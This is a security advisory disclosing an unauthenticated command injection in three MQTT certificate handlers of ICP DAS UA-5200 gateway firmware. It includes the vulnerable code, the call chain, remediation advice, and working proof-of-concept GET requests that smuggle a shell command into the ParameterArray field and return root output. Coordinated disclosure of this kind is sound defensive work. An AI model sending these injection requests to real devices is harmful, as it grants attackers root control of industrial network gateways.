# [CVE-TBD] ICP DAS UA-5200 1.4.6.0 Unauthenticated Command Injection in MQTT Broker Certificate Update Handlers

## VulDB Submission Fields

- Vendor: ICP DAS
- Product: UA-5200
- Version or Commit: 1.4.6.0
- Vulnerability: OS Command Injection (CWE-78)
- Advisory / Exploit URL: https://github.com/Zimo-666/cves/tree/main/icpdas-ua-5200/06-mqtt-broker-certificate-command-injection
- Description:

```
The MQTT broker certificate update handlers of ICP DAS UA-5200 firmware v1.4.6.0 (UA-5231, OS image build 2025-06-27, tested) build a shell command by concatenating the request parameter into `mv -f /app/Web/Temporary/${Parameter} <destination>` and run it with child_process.execSync; the parameter is not quoted or validated, and the /CGI dispatcher and the corresponding Socket.IO events perform no authentication. Reproduction: GET /CGI?RestApi=UpdateMqttBrokerCACertificate&ParameterArray=%3Bid%3E%2Fdev%2Fshm%2Fua5200_mqtt_proof%3B%23 returns true and /dev/shm/ua5200_mqtt_proof contains "uid=0(root) gid=0(root) groups=0(root)"; the same result is obtained with UpdateMqttBrokerCertificate and UpdateMqttBrokerPrivateKey. An unauthenticated attacker can therefore execute arbitrary commands as root on the device. The affected handlers are reachable through /CGI and through the unauthenticated Socket.IO events of the same names. Proposed CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8).
```

---

## Technical Disclosure

### Summary

Three MQTT broker certificate management handlers interpolate a request parameter into an `mv` shell command. Shell metacharacters in the parameter are executed as root, without any authentication, giving remote code execution.

### Affected Product and Firmware

- Vendor: ICP DAS Co., Ltd.
- Product: UA-5200 series IIoT edge gateway (the tested unit reports UA-5231)
- Firmware: OS image v1.4.6.0, build date 2025-06-27, SHA-256 `8168db265090cd5e2a2fff0ffb8295c6e632ac15362b57b30d6f3bae158347d4`
- Components: `/app/Web/Server/ArmAngstromInstructionSet.js` (`_UpdateMqttBrokerCACertificate_`, `_UpdateMqttBrokerCertificate_`, `_UpdateMqttBrokerPrivateKey_`), `/app/Web/app.js` (unauthenticated `/CGI` dispatcher and Socket.IO events), Node.js service running as root.

### Vulnerability Details and Root Cause

```js
ArmAngstromInstructionSet.prototype._UpdateMqttBrokerCACertificate_ = function (Parameter) {
  try {
    execSync("rm -rf /app/Certificates/MQTT/broker/certs/*");
    execSync(`mv -f /app/Web/Temporary/${Parameter} /app/Certificates/MQTT/broker/cacerts`);
    execSync("rm -rf /app/Web/Temporary/*");
    Return = true;
```

The parameter is inserted into the shell command without quoting. A value such as `;id>/dev/shm/proof;#` terminates the `mv` command and runs the injected command as root. The certificate and private key handlers use the same construction with different destinations. The first `rm -rf` only clears the (empty) certificate directories shipped in the image before the injected command runs.

### Vulnerable Component / Function / Call Chain

```
HTTP GET /CGI?RestApi=UpdateMqttBrokerCACertificate&ParameterArray=<injection>
  -> app.js: app.get('/CGI', ...)                       (no authentication)
  -> CommandFunction["UpdateMqttBrokerCACertificate"](ParameterArray)
  -> execSync(`mv -f /app/Web/Temporary/${Parameter} ...`)
  -> /bin/sh -c "... ; <injected command> ; ..."   -> root code execution
```

The Socket.IO events `UpdateMqttBrokerCACertificate`, `UpdateMqttBrokerCertificate` and `UpdateMqttBrokerPrivateKey` are also unauthenticated and reach the same handlers.

### Authentication Requirements and Attack Conditions

- No credentials, session or token are required.
- The device's HTTP management port (or the Socket.IO endpoint on the same port) must be reachable.
- No certificate file needs to exist; the injected command runs even though the `mv` source is missing.

### Proof of Concept and Reproduction

`poc.sh` runs the injection against the three handlers and fetches the proof file:

```
sh poc.sh <host> [port]
```

Requests:

```
GET /CGI?RestApi=UpdateMqttBrokerCACertificate&ParameterArray=%3Bid%3E%2Fdev%2Fshm%2Fua5200_mqtt_proof%3B%23
GET /CGI?RestApi=UpdateMqttBrokerCertificate&ParameterArray=%3Bid%3E%2Fdev%2Fshm%2Fua5200_mqtt_proof%3B%23
GET /CGI?RestApi=UpdateMqttBrokerPrivateKey&ParameterArray=%3Bid%3E%2Fdev%2Fshm%2Fua5200_mqtt_proof%3B%23
GET /DownloadFile/ua5200_mqtt_proof
```

Expected result:

```
true
true
true
uid=0(root) gid=0(root) groups=0(root)
```

### Observed Results and Evidence

In the validated environment each of the three requests returned `true`, and the proof file contained `uid=0(root) gid=0(root) groups=0(root)` after every call. The web interface remained reachable, and the certificate directories (empty in the firmware image) were not populated.

### Security Impact

An unauthenticated attacker can execute arbitrary commands as root on the gateway through the certificate management interface. This allows full device compromise, tampering with TLS material, disabling the industrial runtime, and using the gateway as a foothold in the control network.

### CWE and CVSS Vector

- CWE-78: Improper Neutralization of Special Elements used in an OS Command ('OS Command Injection')
- CWE-306: Missing Authentication for Critical Function (related)
- CVSS:3.1/AV:A/AC:L/PR:N/UI:N/S:U/C:H/I:H/A:H (8.8)

### Related CVEs / Novelty Analysis

CVE-2026-84059 covers command injection in the `SetHostname` handler and does not cover the MQTT certificate handlers. The IPv4/IPv6 network configuration injections are separate handlers and commands. No public CVE or advisory for these MQTT certificate handlers was found.

### Suggested Remediation

- Do not build shell commands from request data; use `execFile`/`spawn` with an argument array, or use `fs.rename`/`fs.copyFile` for file moves.
- Validate the uploaded file name with `path.basename` and an extension allow-list.
- Require an authenticated administrative session for certificate management and for the Socket.IO events.

### Disclosure Status

Reported to the vendor through the coordinated disclosure process; CVE ID requested (CVE-TBD). This directory is the public advisory.
